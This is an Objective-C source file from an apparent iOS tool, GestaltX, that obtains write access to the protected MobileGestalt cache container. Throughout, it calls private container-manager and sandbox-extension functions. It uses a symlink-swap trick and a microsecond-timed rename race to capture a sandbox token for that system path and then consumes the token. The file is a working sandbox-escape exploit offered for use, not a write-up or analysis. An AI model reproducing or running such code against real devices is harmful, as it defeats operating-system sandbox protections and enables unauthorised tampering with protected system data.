// SPDX-License-Identifier: GPL-3.0-only
//
//  GXMGTokenAccess.m
//  GestaltX

#import "GXMGTokenAccess.h"
#import "GXCacheDirectory.h"
#import "GXEntitlementsReader.h"
#import "GXHotd0gAccess.h"
#import "worse_query.h"

#import <dlfcn.h>
#import <errno.h>
#import <pthread.h>
#import <stdarg.h>
#import <string.h>
#import <sys/stat.h>
#import <time.h>
#import <unistd.h>
#import <xpc/xpc.h>

static NSString *const GXMGSystemGroupContainer =
    @"/private/var/containers/Shared/SystemGroup/systemgroup.com.apple.mobilegestaltcache";
static NSString *const GXMGSystemGroupCaches =
    @"/private/var/containers/Shared/SystemGroup/systemgroup.com.apple.mobilegestaltcache/Library/Caches";
static NSString *const GXMGAppGroupParent =
    @"/private/var/mobile/Containers/Shared/AppGroup";

static NSString *gMGLogTag = @"mgcache";

static void GXMLog(NSString *format, ...) NS_FORMAT_FUNCTION(1, 2);
static void GXMLog(NSString *format, ...) {
    va_list arguments;
    va_start(arguments, format);
    NSString *line = [[NSString alloc] initWithFormat:format arguments:arguments];
    va_end(arguments);
    NSString *tagged = [NSString stringWithFormat:@"[%@] %@", gMGLogTag, line];
    NSLog(@"%@", tagged);
    {
        NSString *documents = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
        if (documents.length) {
            NSString *path = [documents stringByAppendingPathComponent:@"gestaltx.log"];
            NSString *payload = [tagged stringByAppendingString:@"\n"];
            NSFileHandle *handle = [NSFileHandle fileHandleForWritingAtPath:path];
            if (handle) {
                [handle seekToEndOfFile];
                [handle writeData:[payload dataUsingEncoding:NSUTF8StringEncoding]];
                [handle closeFile];
            } else {
                [payload writeToFile:path atomically:YES encoding:NSUTF8StringEncoding error:nil];
            }
        }
    }
    [[NSNotificationCenter defaultCenter] postNotificationName:@"GestaltX.worse_query.log"
                                                       object:nil
                                                     userInfo:@{@"message": tagged}];
}

typedef struct {
    void *(*q_create)(void);
    void (*q_free)(void *);
    void (*set_class)(void *, uint64_t);
    void (*set_groups)(void *, xpc_object_t);
    void (*set_flags)(void *, uint64_t);
    void (*set_part)(void *, uint64_t);
    int (*q_iter)(void *, id);
    char *(*c_tok)(void *);
    const char *(*o_path)(void *);
    int64_t (*consume)(const char *);
    int (*release)(int64_t);
} GXMGAPI;

static GXMGAPI gMGAPI;
static BOOL gMGAPILoaded;
static NSLock *gMGAcquireLock;
static NSMutableDictionary<NSString *, id> *gMGLastDiagnostics;

static NSLock *GXMLock(void) {
    static dispatch_once_t once;
    dispatch_once(&once, ^{ gMGAcquireLock = [NSLock new]; });
    return gMGAcquireLock;
}

static BOOL GXMGLoadAPI(void) {
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        memset(&gMGAPI, 0, sizeof(gMGAPI));
        void *library = dlopen("/usr/lib/system/libsystem_containermanager.dylib", RTLD_NOW | RTLD_LOCAL);
        if (library) {
            gMGAPI.q_create = dlsym(library, "container_query_create");
            gMGAPI.q_free = dlsym(library, "container_query_free");
            gMGAPI.set_class = dlsym(library, "container_query_set_class");
            gMGAPI.set_groups = dlsym(library, "container_query_set_group_identifiers");
            gMGAPI.set_flags = dlsym(library, "container_query_operation_set_flags");
            gMGAPI.set_part = dlsym(library, "container_query_operation_set_part");
            gMGAPI.q_iter = dlsym(library, "container_query_iterate_results_sync");
            gMGAPI.c_tok = dlsym(library, "container_copy_sandbox_token");
            gMGAPI.o_path = dlsym(library, "container_object_get_path");
        }
        gMGAPI.consume = dlsym(RTLD_DEFAULT, "sandbox_extension_consume");
        gMGAPI.release = dlsym(RTLD_DEFAULT, "sandbox_extension_release");
        gMGAPILoaded = gMGAPI.q_create && gMGAPI.q_free && gMGAPI.set_class &&
                       gMGAPI.set_groups && gMGAPI.set_flags && gMGAPI.set_part &&
                       gMGAPI.q_iter && gMGAPI.c_tok && gMGAPI.o_path && gMGAPI.consume;
    });
    return gMGAPILoaded;
}

static double GXMGNowUs(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (double)ts.tv_sec * 1e6 + (double)ts.tv_nsec / 1e3;
}

static xpc_object_t GXMGXPCArray(NSArray<NSString *> *groups) {
    xpc_object_t array = xpc_array_create(NULL, 0);
    for (NSString *group in groups) {
        xpc_array_append_value(array, xpc_string_create(group.UTF8String));
    }
    return array;
}

static NSString *GXMGTokenPath(NSString *token) {
    if (![token isKindOfClass:NSString.class]) return @"";
    for (NSString *piece in [token componentsSeparatedByString:@";"]) {
        if ([piece hasPrefix:@"/"]) return piece;
    }
    return @"";
}

static NSArray<NSString *> *GXMGQuery(NSString *group, uint64_t part, uint64_t flags,
                                      NSArray<NSString *> * _Nullable * _Nullable tokensOut) {
    if (!GXMGLoadAPI()) return @[];
    void *query = gMGAPI.q_create();
    if (!query) return @[];
    gMGAPI.set_class(query, 7);
    gMGAPI.set_groups(query, GXMGXPCArray(@[group]));
    gMGAPI.set_part(query, part);
    gMGAPI.set_flags(query, flags);
    NSMutableArray<NSString *> *paths = [NSMutableArray array];
    NSMutableArray<NSString *> *tokens = [NSMutableArray array];
    gMGAPI.q_iter(query, ^int(void *object) {
        const char *path = gMGAPI.o_path ? gMGAPI.o_path(object) : NULL;
        [paths addObject:path ? [NSString stringWithUTF8String:path] : @""];
        char *token = gMGAPI.c_tok ? gMGAPI.c_tok(object) : NULL;
        if (token) {
            [tokens addObject:[NSString stringWithUTF8String:token]];
            free(token);
        } else {
            [tokens addObject:@""];
        }
        return 1;
    });
    gMGAPI.q_free(query);
    if (tokensOut) *tokensOut = [tokens copy];
    return [paths copy];
}

static NSString * _Nullable GXMGContainerPathForGroup(NSString *group) {
    NSArray<NSString *> *paths = GXMGQuery(group, 0, 0x900000001ULL, nil); // createIfNecessary
    NSString *path = paths.count ? paths.firstObject : nil;
    if (!path.length) {
        NSURL *url = [NSFileManager.defaultManager containerURLForSecurityApplicationGroupIdentifier:group];
        path = url.path;
    }
    return path.length ? path : nil;
}

static void GXMGEnsureRealCaches(NSString *containerPath) {
    if (!containerPath.length) return;
    NSString *library = [containerPath stringByAppendingPathComponent:@"Library"];
    mkdir(library.fileSystemRepresentation, 0755);
    NSString *caches = [library stringByAppendingPathComponent:@"Caches"];
    struct stat st;
    if (lstat(caches.fileSystemRepresentation, &st) == 0 && S_ISLNK(st.st_mode)) {
        unlink(caches.fileSystemRepresentation);
    }
    if (lstat(caches.fileSystemRepresentation, &st) != 0) {
        mkdir(caches.fileSystemRepresentation, 0755);
    } else if (!S_ISDIR(st.st_mode)) {
        unlink(caches.fileSystemRepresentation);
        mkdir(caches.fileSystemRepresentation, 0755);
    }
}

static int64_t GXMGGrantAppGroupParent(NSMutableDictionary<NSString *, id> *diagnostics) {
    if (![GXHotd0gAccess supported]) {
        GXMLog(@"parent grant unsupported on this OS");
        return GXMGTokenErrorParentGrant;
    }
    NSString *route = nil;
    NSDictionary<NSString *, id> *detail = nil;
    int64_t handle = [GXHotd0gAccess acquireDirectBookmarkPath:GXMGAppGroupParent];
    if (handle >= 0) {
        route = @"bookmark";
        diagnostics[@"parentHandle"] = @(handle);
        diagnostics[@"parentRoute"] = route;
        diagnostics[@"parentTokenClass"] = @"direct";
        GXMLog(@"parent grant handle=%lld route=bookmark tokenClass=direct",
               (long long)handle);
        return handle;
    }
    handle = [GXHotd0gAccess acquirePath:GXMGAppGroupParent route:&route detail:&detail];
    diagnostics[@"parentHandle"] = @(handle);
    diagnostics[@"parentRoute"] = route ?: @"";
    diagnostics[@"parentTokenClass"] = detail[@"tokenClass"] ?: @"";
    GXMLog(@"parent grant handle=%lld route=%@ tokenClass=%@ failure=%@",
           (long long)handle, route ?: @"-", detail[@"tokenClass"] ?: @"-", detail[@"failure"] ?: @"-");
    if (handle >= 0) return handle;
    return GXMGTokenErrorParentGrant;
}

static BOOL GXMGTestParentWrite(NSMutableDictionary<NSString *, id> *diagnostics) {
    NSString *test = [GXMGAppGroupParent stringByAppendingPathComponent:
                      [NSString stringWithFormat:@".gx_race_perm_%d", getpid()]];
    unlink(test.fileSystemRepresentation);
    errno = 0;
    int result = symlink("/private/tmp", test.fileSystemRepresentation);
    int code = errno;
    unlink(test.fileSystemRepresentation);
    diagnostics[@"parentWrite"] = @(result == 0 ? 0 : code);
    GXMLog(@"parent write symlink=%d errno=%d", result == 0 ? 0 : code, code);
    return result == 0;
}

#pragma mark - race query thread

static NSString *gMGRaceGroup;
static uint64_t gMGRaceFlags;
static volatile int gMGRaceGo;
static volatile double gMGRaceStart;
static volatile double gMGRaceEnd;
static NSArray<NSString *> *gMGRacePaths;
static NSArray<NSString *> *gMGRaceTokens;
static int gMGRaceCount;

static void *GXMGQueryThread(void *argument) {
    (void)argument;
    @autoreleasepool {
        NSMutableArray<NSString *> *paths = [NSMutableArray array];
        NSMutableArray<NSString *> *tokens = [NSMutableArray array];
        void *query = gMGAPI.q_create();
        if (!query) {
            gMGRacePaths = @[];
            gMGRaceTokens = @[];
            gMGRaceCount = 0;
            return NULL;
        }
        gMGAPI.set_class(query, 7);
        gMGAPI.set_groups(query, GXMGXPCArray(@[gMGRaceGroup]));
        gMGAPI.set_part(query, 3);
        gMGAPI.set_flags(query, gMGRaceFlags);
        gMGRaceStart = GXMGNowUs();
        gMGRaceGo = 1;
        gMGAPI.q_iter(query, ^int(void *object) {
            const char *path = gMGAPI.o_path ? gMGAPI.o_path(object) : NULL;
            [paths addObject:path ? [NSString stringWithUTF8String:path] : @""];
            char *token = gMGAPI.c_tok ? gMGAPI.c_tok(object) : NULL;
            if (token) {
                [tokens addObject:[NSString stringWithUTF8String:token]];
                free(token);
            } else {
                [tokens addObject:@""];
            }
            return 1;
        });
        gMGRaceEnd = GXMGNowUs();
        gMGRacePaths = [paths copy];
        gMGRaceTokens = [tokens copy];
        gMGRaceCount = (int)paths.count;
        gMGAPI.q_free(query);
    }
    return NULL;
}

static int64_t GXMGRaceTokenForGroup(NSString *group, NSMutableDictionary<NSString *, id> *diagnostics) {
    NSString *containerPath = GXMGContainerPathForGroup(group);
    GXMLog(@"race group=%@ P=%@", group, containerPath ?: @"-");
    if (!containerPath.length) return GXMGTokenErrorRaceFailed;
    const uint64_t flags = 0xA300000000ULL; // includePath|includeInfo|includeCreator|type3
    // A verify miss and a normal result alternate when the container cache entry
    // is recreated between attempts. Sweep in 2 us steps so the attempts that
    // land after verify still cover 0..240 us at 4 us spacing.
    for (int attempt = 0; attempt < 120; attempt++) {
        if (!containerPath.length) {
            containerPath = GXMGContainerPathForGroup(group);
            if (!containerPath.length) break;
        }
        GXMGEnsureRealCaches(containerPath);
        int delay = attempt * 2 + (int)arc4random_uniform(2);
        NSString *symbolic = [GXMGAppGroupParent stringByAppendingPathComponent:
                              [NSString stringWithFormat:@".gx_sw_%d_%d", getpid(), attempt]];
        NSString *temporary = [GXMGAppGroupParent stringByAppendingPathComponent:
                               [NSString stringWithFormat:@".gx_tp_%d_%d", getpid(), attempt]];
        unlink(symbolic.fileSystemRepresentation);
        rmdir(temporary.fileSystemRepresentation);
        if (symlink(GXMGSystemGroupContainer.fileSystemRepresentation, symbolic.fileSystemRepresentation) != 0) {
            GXMLog(@"race attempt%d symlink setup failed errno=%d", attempt, errno);
            break;
        }
        gMGRaceGroup = group;
        gMGRaceFlags = flags;
        gMGRaceGo = 0;
        gMGRaceStart = 0;
        gMGRaceEnd = 0;
        gMGRacePaths = nil;
        gMGRaceTokens = nil;
        gMGRaceCount = -1;
        pthread_t thread;
        if (pthread_create(&thread, NULL, GXMGQueryThread, NULL) != 0) {
            GXMLog(@"race attempt%d pthread_create failed", attempt);
            unlink(symbolic.fileSystemRepresentation);
            break;
        }
        while (!gMGRaceGo) usleep(50);
        double deadline = gMGRaceStart + delay;
        while (GXMGNowUs() < deadline) {}
        errno = 0;
        int movedContainer = rename(containerPath.fileSystemRepresentation, temporary.fileSystemRepresentation);
        int containerError = errno;
        int installedLink = -1;
        int linkError = 0;
        if (movedContainer == 0) {
            errno = 0;
            installedLink = rename(symbolic.fileSystemRepresentation, containerPath.fileSystemRepresentation);
            linkError = errno;
        }
        pthread_join(thread, NULL);
        if (installedLink == 0) {
            rename(containerPath.fileSystemRepresentation, symbolic.fileSystemRepresentation);
            rename(temporary.fileSystemRepresentation, containerPath.fileSystemRepresentation);
        } else if (movedContainer == 0) {
            rename(temporary.fileSystemRepresentation, containerPath.fileSystemRepresentation);
        }
        unlink(symbolic.fileSystemRepresentation);
        rmdir(temporary.fileSystemRepresentation);

        NSArray<NSString *> *paths = gMGRacePaths ?: @[];
        NSArray<NSString *> *tokens = gMGRaceTokens ?: @[];
        int count = gMGRaceCount;
        double duration = gMGRaceEnd - gMGRaceStart;
        int found = 0;
        NSString *mgToken = nil;
        NSString *prefix = [containerPath stringByAppendingString:@"/"];
        for (NSUInteger index = 0; index < paths.count; index++) {
            NSString *path = paths[index];
            NSString *token = index < tokens.count ? tokens[index] : @"";
            if ([path isEqualToString:containerPath] || [path hasPrefix:prefix]) found = 1;
            if ([token rangeOfString:@"systemgroup.com.apple.mobilegestaltcache"].location != NSNotFound) {
                mgToken = token;
            }
        }
        GXMLog(@"race attempt%d D=%d dur=%.0fus cnt=%d found=%d r1=%d(e%d) r2=%d(e%d)",
               attempt, delay, duration, count, found,
               movedContainer, containerError, installedLink, linkError);
        if (mgToken.length) {
            NSString *tokenPath = GXMGTokenPath(mgToken);
            GXMLog(@"race WIN parent token path=%@ tail=%@", tokenPath,
                   mgToken.length > 180 ? [mgToken substringFromIndex:mgToken.length - 180] : mgToken);
            if (![tokenPath hasPrefix:GXMGSystemGroupCaches]) {
                GXMLog(@"race token path mismatch; ignoring");
                continue;
            }
            int64_t handle = gMGAPI.consume(mgToken.UTF8String);
            if (handle >= 0) {
                diagnostics[@"raceAttempts"] = @(attempt + 1);
                diagnostics[@"raceDelay"] = @(delay);
                diagnostics[@"tokenTail"] = mgToken.length > 200 ? [mgToken substringFromIndex:mgToken.length - 200] : mgToken;
                return handle;
            }
            GXMLog(@"race consume failed handle=%lld errno=%d", (long long)handle, errno);
            return GXMGTokenErrorConsume;
        }
        if (!found || count < 1) {
            NSString *orphan = [GXMGAppGroupParent stringByAppendingPathComponent:
                                [NSString stringWithFormat:@".gx_orphan_%d_%d", getpid(), attempt]];
            errno = 0;
            int hidden = rename(containerPath.fileSystemRepresentation, orphan.fileSystemRepresentation);
            GXMLog(@"race attempt%d verify-miss hideP r=%d errno=%d", attempt, hidden, errno);
            NSString *recovered = GXMGContainerPathForGroup(group);
            GXMLog(@"race attempt%d recover P=%@", attempt, recovered ?: @"-");
            if (!recovered.length) break;
            containerPath = recovered;
        }
    }
    return GXMGTokenErrorRaceFailed;
}

static int64_t GXMGLegacyTokenForGroup(NSString *group, NSMutableDictionary<NSString *, id> *diagnostics) {
    NSString *containerPath = GXMGContainerPathForGroup(group);
    if (!containerPath.length) return GXMGTokenErrorLegacyFailed;
    GXMGEnsureRealCaches(containerPath);
    NSString *caches = [containerPath stringByAppendingPathComponent:@"Library/Caches"];
    __block int64_t acquired = GXMGTokenErrorLegacyFailed;
    __block NSString *tokenTail = @"";
    NSError *restoreError = nil;
    BOOL restored = GXWithTemporaryCacheLink([NSURL fileURLWithPath:caches], GXMGSystemGroupCaches, ^int64_t {
        NSArray<NSString *> *tokens = nil;
        NSArray<NSString *> *paths = GXMGQuery(group, 3, 0x8100000000ULL, &tokens);
        NSString *token = (tokens.count && tokens.firstObject.length) ? tokens.firstObject : nil;
        tokenTail = token.length > 180 ? [token substringFromIndex:token.length - 180] : (token ?: @"");
        GXMLog(@"legacy query group=%@ count=%lu tok=%d tail=%@",
               group, (unsigned long)paths.count, token ? 1 : 0, tokenTail.length ? tokenTail : @"-");
        if (!token.length) return GXMGTokenErrorLegacyFailed;
        NSString *tokenPath = GXMGTokenPath(token);
        if (![tokenPath hasPrefix:GXMGSystemGroupCaches]) {
            GXMLog(@"legacy token path mismatch: %@", tokenPath);
            return GXMGTokenErrorConsume;
        }
        int64_t handle = gMGAPI.consume(token.UTF8String);
        if (handle < 0) {
            GXMLog(@"legacy consume failed handle=%lld errno=%d", (long long)handle, errno);
            return GXMGTokenErrorConsume;
        }
        return handle;
    }, &acquired, &restoreError);
    if (!restored) {
        if (acquired >= 0) {
            if (gMGAPI.release) gMGAPI.release(acquired);
            acquired = GXMGTokenErrorConsume;
        }
        GXMLog(@"legacy Caches restore failed: %@", restoreError.localizedDescription ?: @"unknown");
    }
    if (acquired >= 0) {
        diagnostics[@"legacyTokenTail"] = tokenTail;
        diagnostics[@"legacyGroup"] = group;
    }
    return acquired;
}

@implementation GXMGTokenAccess

+ (BOOL)handlesPath:(NSString *)path {
    if (![path isKindOfClass:NSString.class] || !path.length) return NO;
    NSString *canonical = [path hasPrefix:@"/var/"] ? [@"/private" stringByAppendingString:path] : path;
    return [canonical isEqualToString:GXMGSystemGroupContainer] ||
           [canonical hasPrefix:[GXMGSystemGroupContainer stringByAppendingString:@"/"]];
}

+ (int64_t)acquireForPath:(NSString *)path {
    return [self acquireForPath:path route:GXAccessRouteSelected()];
}

+ (int64_t)acquireForPath:(NSString *)path route:(GXAccessRoute)selectedRoute {
    if (![self handlesPath:path]) return GXMGTokenErrorUnsupported;
    NSLock *lock = GXMLock();
    [lock lock];
    @try {
        NSMutableDictionary<NSString *, id> *diagnostics = [NSMutableDictionary dictionary];
        diagnostics[@"path"] = path;
        diagnostics[@"route"] = GXAccessRouteName(selectedRoute);
        gMGLastDiagnostics = diagnostics;
        if (!GXMGLoadAPI()) {
            gMGLogTag = @"access";
            GXMLog(@"container-manager symbols unavailable");
            return GXMGTokenErrorLibrary;
        }
        NSArray<NSString *> *groups = [GXEntitlementsReader usableAppGroups];
        diagnostics[@"groups"] = groups;
        NSOperatingSystemVersion os = NSProcessInfo.processInfo.operatingSystemVersion;
        BOOL needRace = (os.majorVersion > 27) || (os.majorVersion == 27 && os.minorVersion >= 3);
        NSString *osText = [NSString stringWithFormat:@"%ld.%ld.%ld", (long)os.majorVersion, (long)os.minorVersion, (long)os.patchVersion];
        diagnostics[@"os"] = osText;
        if (!groups.count) {
            gMGLogTag = selectedRoute == GXAccessRouteWorseQuery ? @"worse_query" :
                        (selectedRoute == GXAccessRouteHotd0g ? @"splork" : @"access");
            GXMLog(@"acquire path=%@ os=%@ route=%@: no usable signed App Group", path, osText, GXAccessRouteName(selectedRoute));
            return GXMGTokenErrorNoGroup;
        }

        // Manual hotd0g on pre-27.3: hotd0g parent grant (Photos route) plus the
        // legacy App Group container query that produces the MG scope on this OS.
        if (selectedRoute == GXAccessRouteHotd0g && !needRace) {
            gMGLogTag = @"splork";
            diagnostics[@"mode"] = @"splork+legacy";
            GXMLog(@"acquire path=%@ os=%@ route=splork (parent grant + legacy App Group query) groups=%@",
                   path, osText, [groups componentsJoinedByString:@","] ?: @"-");
            int64_t parentHandle = GXMGGrantAppGroupParent(diagnostics);
            BOOL parentWritable = GXMGTestParentWrite(diagnostics);
            diagnostics[@"canRace"] = @(parentWritable);
            if (parentHandle < 0 || !parentWritable) {
                GXMLog(@"splork parent grant did not open the App Group parent; trying legacy App Group query");
            }
            gMGLogTag = @"mgcache";
            GXMLog(@"legacy App Group query (selected route=splork)");
            int64_t handle = GXMGTokenErrorLegacyFailed;
            for (NSString *group in groups) {
                handle = GXMGLegacyTokenForGroup(group, diagnostics);
                if (handle >= 0) break;
            }
            if (parentHandle >= 0) {
                if (gMGAPI.release) gMGAPI.release(parentHandle);
                parentHandle = -1;
            }
            if (handle < 0) handle = GXMGTokenErrorLegacyFailed;
            diagnostics[@"handle"] = @(handle);
            if (handle >= 0) {
                BOOL writable = access(GXMGSystemGroupCaches.fileSystemRepresentation, W_OK) == 0;
                diagnostics[@"cachesWritable"] = @(writable);
                GXMLog(@"granted handle=%lld cachesWritable=%d", (long long)handle, writable);
                return handle;
            }
            gMGLogTag = @"splork";
            GXMLog(@"failed: %@ (%lld)", [self descriptionForError:handle], (long long)handle);
            return handle;
        }

        // Worse_query route (manual), or Auto on iOS < 27.3.
        if (selectedRoute == GXAccessRouteWorseQuery || !needRace) {
            gMGLogTag = @"worse_query";
            diagnostics[@"mode"] = @"legacy";
            GXMLog(@"acquire path=%@ os=%@ selected=%@ method=worse_query mode=legacy groups=%@",
                   path, osText, GXAccessRouteName(selectedRoute), [groups componentsJoinedByString:@","] ?: @"-");
            int64_t handle = GXMGTokenErrorLegacyFailed;
            for (NSString *group in groups) {
                handle = GXMGLegacyTokenForGroup(group, diagnostics);
                if (handle >= 0) break;
            }
            if (handle < 0) handle = GXMGTokenErrorLegacyFailed;
            diagnostics[@"handle"] = @(handle);
            if (handle >= 0) {
                BOOL writable = access(GXMGSystemGroupCaches.fileSystemRepresentation, W_OK) == 0;
                diagnostics[@"cachesWritable"] = @(writable);
                GXMLog(@"granted handle=%lld cachesWritable=%d", (long long)handle, writable);
                return handle;
            }
            GXMLog(@"failed: %@ (%lld)", [self descriptionForError:handle], (long long)handle);
            return handle;
        }

        // iOS 27.3+: hotd0g parent grant + single-group race.
        gMGLogTag = @"splork";
        diagnostics[@"mode"] = @"race";
        GXMLog(@"acquire path=%@ os=%@ selected=%@ mode=race groups=%@",
               path, osText, GXAccessRouteName(selectedRoute), [groups componentsJoinedByString:@","] ?: @"-");
        int64_t parentHandle = GXMGGrantAppGroupParent(diagnostics);
        BOOL canRace = GXMGTestParentWrite(diagnostics);
        diagnostics[@"canRace"] = @(canRace);
        if (!canRace) {
            GXMLog(@"race unavailable: no write access to App Group parent (grant=%lld)", (long long)parentHandle);
        }
        int64_t handle = GXMGTokenErrorRaceFailed;
        if (canRace) {
            gMGLogTag = @"mgcache";
            for (NSString *group in groups) {
                handle = GXMGRaceTokenForGroup(group, diagnostics);
                if (handle >= 0) break;
            }
        }
        if (parentHandle >= 0) {
            if (gMGAPI.release) gMGAPI.release(parentHandle);
            parentHandle = -1;
        }
        if (handle >= 0) {
            diagnostics[@"handle"] = @(handle);
            BOOL writable = access(GXMGSystemGroupCaches.fileSystemRepresentation, W_OK) == 0;
            diagnostics[@"cachesWritable"] = @(writable);
            GXMLog(@"granted handle=%lld cachesWritable=%d", (long long)handle, writable);
            return handle;
        }
        if (selectedRoute == GXAccessRouteAuto) {
            gMGLogTag = @"worse_query";
            GXMLog(@"splork race failed; trying worse_query legacy route");
            for (NSString *group in groups) {
                handle = GXMGLegacyTokenForGroup(group, diagnostics);
                if (handle >= 0) break;
            }
            if (handle >= 0) {
                diagnostics[@"handle"] = @(handle);
                BOOL writable = access(GXMGSystemGroupCaches.fileSystemRepresentation, W_OK) == 0;
                diagnostics[@"cachesWritable"] = @(writable);
                GXMLog(@"granted handle=%lld cachesWritable=%d", (long long)handle, writable);
                return handle;
            }
            handle = GXMGTokenErrorRaceFailed;
        }
        diagnostics[@"handle"] = @(handle);
        gMGLogTag = selectedRoute == GXAccessRouteHotd0g ? @"splork" : @"access";
        GXMLog(@"failed: %@ (%lld)", [self descriptionForError:handle], (long long)handle);
        return handle;
    } @finally {
        [lock unlock];
    }
}

+ (NSDictionary<NSString *, id> *)diagnostics {
    return gMGLastDiagnostics ? [gMGLastDiagnostics copy] : @{};
}

+ (NSString *)descriptionForError:(int64_t)code {
    switch (code) {
        case GXMGTokenErrorUnsupported: return @"not a MobileGestalt cache path";
        case GXMGTokenErrorNoGroup: return @"no usable signed App Group";
        case GXMGTokenErrorLibrary: return @"container manager symbols unavailable";
        case GXMGTokenErrorParentGrant: return @"splork could not grant the App Group parent";
        case GXMGTokenErrorRaceFailed: return @"27.3 race did not obtain the MobileGestalt token";
        case GXMGTokenErrorLegacyFailed: return @"legacy symlink query returned no token";
        case GXMGTokenErrorConsume: return @"the MobileGestalt scope token was rejected";
        default: return @"unknown MobileGestalt token failure";
    }
}

@end
